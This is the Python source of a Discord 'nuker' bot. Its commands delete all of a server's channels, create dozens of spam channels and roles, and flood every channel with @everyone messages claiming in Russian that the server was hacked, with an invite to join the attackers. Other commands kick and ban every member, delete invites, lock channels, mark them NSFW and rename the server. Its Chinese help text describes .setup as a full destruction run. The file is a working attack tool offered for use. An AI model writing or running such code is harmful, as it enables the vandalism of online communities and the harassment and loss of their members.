import asyncio
import random
import discord
from discord.ext import commands

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix='.', intents=intents, help_command=None)

EMOJI_LIST = [
    "🗿", "💀", "⚠", "🍬", "😱", "👿", "😈", "🤮", "🤢", "🥶",
    "👀", "👎", "🖕", "🤏", "🥀", "🔥", "🛑", "🚧", "🚨",
    "🧨", "🔴", "❌", "㊙", "🌐"
]

SPAM_MESSAGE = (
    "# ||@everyone @here||\n"
    "# Привет. Ваш сервер был нами взломан. \n"
    "# Восстановить его уже не получится. Если вас это не устраивает \n"
    "# — почему бы не присоединиться к нам?\n"
    "# 👉 https://discord.gg/6HSMZzNUdv"
)

@bot.event
async def on_ready():
    bot.tree.clear_commands(guild=None)
    await bot.tree.sync()

@bot.command(name='setup')
async def setup_command(ctx):
    guild = ctx.guild
    
    try:
        delete_tasks = [channel.delete() for channel in guild.channels]
        await asyncio.gather(*delete_tasks)
    except Exception:
        pass

    try:
        role_tasks = [guild.create_role(name=f"𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠-{i}") for i in range(1, 21)]
        await asyncio.gather(*role_tasks)
    except Exception:
        pass

    created_channels = []
    try:
        async def create_single_channel():
            random_emoji = random.choice(EMOJI_LIST)
            channel_name = f"【{random_emoji}】𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠"
            return await guild.create_text_channel(name=channel_name)

        channel_tasks = [create_single_channel() for _ in range(50)]
        created_channels = await asyncio.gather(*channel_tasks)
    except Exception:
        pass

    try:
        async def safe_spam(channel):
            for _ in range(20):
                try:
                    await channel.send(SPAM_MESSAGE)
                    await asyncio.sleep(0.05)
                except discord.HTTPException:
                    await asyncio.sleep(1)
                    await channel.send(SPAM_MESSAGE)

        spam_tasks = [safe_spam(channel) for channel in created_channels]
        await asyncio.gather(*spam_tasks)
    except Exception:
        pass

    try:
        image_path = "icon.png" 
        with open(image_path, "rb") as image_file:
            icon_bytes = image_file.read()
            await guild.edit(icon=icon_bytes)
    except Exception:
        pass

    try:
        await guild.edit(name="Ядерная бомба")
    except Exception:
        pass


@bot.command(name='delete')
async def delete_command(ctx):
    guild = ctx.guild
    try:
        delete_tasks = [channel.delete() for channel in guild.channels]
        await asyncio.gather(*delete_tasks)
    except Exception:
        pass


@bot.command(name='kick_all')
async def kick_all_command(ctx):
    guild = ctx.guild
    for member in guild.members:
        if member == ctx.author or member == bot.user or member.bot:
            continue
        try:
            await member.kick(reason="kick_all")
            await asyncio.sleep(0.3)
        except Exception:
            pass


@bot.command(name='ban_all')
async def ban_all_command(ctx):
    guild = ctx.guild
    for member in guild.members:
        if member == ctx.author or member == bot.user or member.bot:
            continue
        try:
            await member.ban(reason="ban_all", delete_message_days=0)
            await asyncio.sleep(0.3)
        except Exception:
            pass


@bot.command(name='leave')
async def leave_command(ctx):
    try:
        await ctx.send("機器人即將離開...")
    except:
        pass
    await ctx.guild.leave()


@bot.command(name='spam')
async def spam_command(ctx):
    guild = ctx.guild

    async def safe_spam(channel):
        for _ in range(15):
            try:
                await channel.send(SPAM_MESSAGE)
                await asyncio.sleep(0.05)
            except Exception:
                break

    text_channels = [c for c in guild.text_channels]
    spam_tasks = [safe_spam(channel) for channel in text_channels]
    await asyncio.gather(*spam_tasks)


@bot.command(name='croles')
async def croles_command(ctx):
    guild = ctx.guild
    try:
        await ctx.send("正在創建 100 個身分組...")
    except:
        pass

    try:
        role_tasks = [guild.create_role(name=f"𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠-{i}") for i in range(1, 101)]
        await asyncio.gather(*role_tasks)
        try:
            await ctx.send("已成功建立 100 個身份組。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='invs_delete')
async def invs_delete_command(ctx):
    guild = ctx.guild
    try:
        invites = await guild.invites()
        delete_tasks = [invite.delete() for invite in invites]
        await asyncio.gather(*delete_tasks)
        try:
            await ctx.send(f"已刪除 {len(invites)} 個邀請連結。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='nsfw_all')
async def nsfw_all_command(ctx):
    guild = ctx.guild
    try:
        tasks = []
        for channel in guild.text_channels:
            tasks.append(channel.edit(nsfw=True))
        await asyncio.gather(*tasks)
        try:
            await ctx.send("已將所有文字頻道設為 NSFW。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='unnsfw_all')
async def unnsfw_all_command(ctx):
    guild = ctx.guild
    try:
        tasks = []
        for channel in guild.text_channels:
            tasks.append(channel.edit(nsfw=False))
        await asyncio.gather(*tasks)
        try:
            await ctx.send("已取消所有文字頻道的 NSFW。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='lock')
async def lock_command(ctx):
    guild = ctx.guild
    try:
        everyone = guild.default_role
        tasks = []
        for channel in guild.text_channels:
            overwrite = channel.overwrites_for(everyone)
            overwrite.send_messages = False
            tasks.append(channel.set_permissions(everyone, overwrite=overwrite))
        await asyncio.gather(*tasks)
        try:
            await ctx.send("已鎖定所有文字頻道。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='unlock')
async def unlock_command(ctx):
    guild = ctx.guild
    try:
        everyone = guild.default_role
        tasks = []
        for channel in guild.text_channels:
            overwrite = channel.overwrites_for(everyone)
            overwrite.send_messages = True
            tasks.append(channel.set_permissions(everyone, overwrite=overwrite))
        await asyncio.gather(*tasks)
        try:
            await ctx.send("已解鎖所有文字頻道。")
        except:
            pass
    except Exception:
        pass


@bot.command(name='help')
async def help_command(ctx):
    help_text = """
**Bot Commands**

`.setup` - 執行完整破壞流程
`.delete` - 刪除伺服器所有頻道
`.kick_all` - 踢出所有人
`.ban_all` - 停權所有人
`.leave` - 機器人離開伺服器
`.spam` - 在所有頻道刷頻
`.croles` - 創建 100 個身分組
`.invs_delete` - 停用所有邀請連結
`.nsfw_all` - 將所有頻道設為 NSFW
`.unnsfw_all` - 取消所有頻道 NSFW
`.lock` - 鎖定所有頻道（禁止發言）
`.unlock` - 解鎖所有頻道
`.help` - 顯示此幫助訊息（傳送到你的私訊）
"""
    try:
        await ctx.author.send(help_text)
    except Exception:
        try:
            await ctx.send("無法發送私訊，請確認你有開啟允許來自伺服器成員的私訊。")
        except:
            pass


bot.run('YOUR_BOT_TOKEN')
